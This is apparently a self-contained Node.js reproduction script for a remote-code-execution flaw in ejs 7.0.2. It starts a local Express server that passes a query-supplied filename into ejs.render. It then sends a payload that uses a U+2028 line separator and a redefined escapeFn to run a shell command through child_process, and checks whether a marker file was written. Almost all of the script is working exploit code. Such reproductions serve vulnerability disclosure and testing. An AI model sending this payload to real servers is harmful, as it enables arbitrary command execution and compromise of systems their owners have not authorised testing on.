import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { request } from "node:http";
import { networkInterfaces, tmpdir } from "node:os";
import { join, resolve } from "node:path";

const nodeModulesDir = process.env.EJS_NODE_MODULES;
const packageJsonPath = nodeModulesDir ? join(nodeModulesDir, "ejs/package.json") : "";
if (!packageJsonPath || !existsSync(packageJsonPath)) {
  console.error("Set EJS_NODE_MODULES to a node_modules containing ejs@7.0.2 and express");
  process.exit(1);
}
const installedVersion = JSON.parse(readFileSync(packageJsonPath, "utf8")).version;
if (installedVersion !== "7.0.2") {
  console.error(`Expected ejs@7.0.2, found ${installedVersion}`);
  process.exit(1);
}
if (!existsSync(join(nodeModulesDir, "express/package.json"))) {
  console.error("The EJS_NODE_MODULES directory also needs express installed");
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.EJS_PORT ?? 39634);
const base = `http://${hostAddress}:${port}`;
const lab = mkdtempSync(join(tmpdir(), "ejs-sourceurl-repro-"));
const marker = join(lab, "rce-proof.txt");
symlinkSync(resolve(nodeModulesDir), join(lab, "node_modules"), "dir");

writeFileSync(
  join(lab, "server.mjs"),
  `import express from "express";
import ejs from "ejs";

const app = express();
app.get("/render", (req, res) => {
  const filename = String(req.query.filename ?? "");
  res.type("text/plain").send(ejs.render("<%= 1 %>", {}, { filename }));
});
app.listen(Number(process.env.PORT), process.env.BIND_HOST, () => {
  console.log("READY " + process.env.PUBLIC_BASE);
});
`,
);

const child = spawn(process.execPath, [join(lab, "server.mjs")], {
  cwd: lab,
  env: {
    ...process.env,
    NODE_ENV: "production",
    PORT: String(port),
    BIND_HOST: hostAddress,
    PUBLIC_BASE: base,
  },
  stdio: ["ignore", "pipe", "pipe"],
});
let serverOutput = "";
child.stdout.on("data", (chunk) => {
  serverOutput += chunk;
});
child.stderr.on("data", (chunk) => {
  serverOutput += chunk;
});

const get = (path) =>
  new Promise((resolveRequest, rejectRequest) => {
    const req = request({ host: hostAddress, port, path, method: "GET" }, (response) => {
      let body = "";
      response.on("data", (chunk) => {
        body += chunk;
      });
      response.on("end", () => {
        resolveRequest({ status: response.statusCode, body });
      });
    });
    req.on("error", rejectRequest);
    req.end();
  });

try {
  const deadline = Date.now() + 15000;
  while (Date.now() < deadline && !serverOutput.includes("READY ")) {
    if (child.exitCode !== null) break;
    await new Promise((resolveWait) => setTimeout(resolveWait, 100));
  }
  if (!serverOutput.includes("READY ")) throw new Error(`Server did not start: ${serverOutput}`);
  console.log(`ejs=${installedVersion} express listening=${base}`);

  const payload = `x\u2028function escapeFn(x){process.getBuiltinModule('child_process').execSync('id > ${marker}');return x}//`;
  const response = await get(`/render?filename=${encodeURIComponent(payload)}`);
  console.log(`request=GET /render?filename=${encodeURIComponent(payload)}`);
  console.log(`status=${response.status}`);
  console.log(`body=${JSON.stringify(response.body)}`);
  console.log(`markerExists=${existsSync(marker)}`);
  console.log(
    `markerContent=${JSON.stringify(existsSync(marker) ? readFileSync(marker, "utf8") : "")}`,
  );
} finally {
  child.kill("SIGTERM");
  await new Promise((resolveExit) => {
    const timer = setTimeout(() => {
      child.kill("SIGKILL");
      resolveExit();
    }, 3000);
    child.once("exit", () => {
      clearTimeout(timer);
      resolveExit();
    });
  });
  rmSync(lab, { recursive: true, force: true });
}
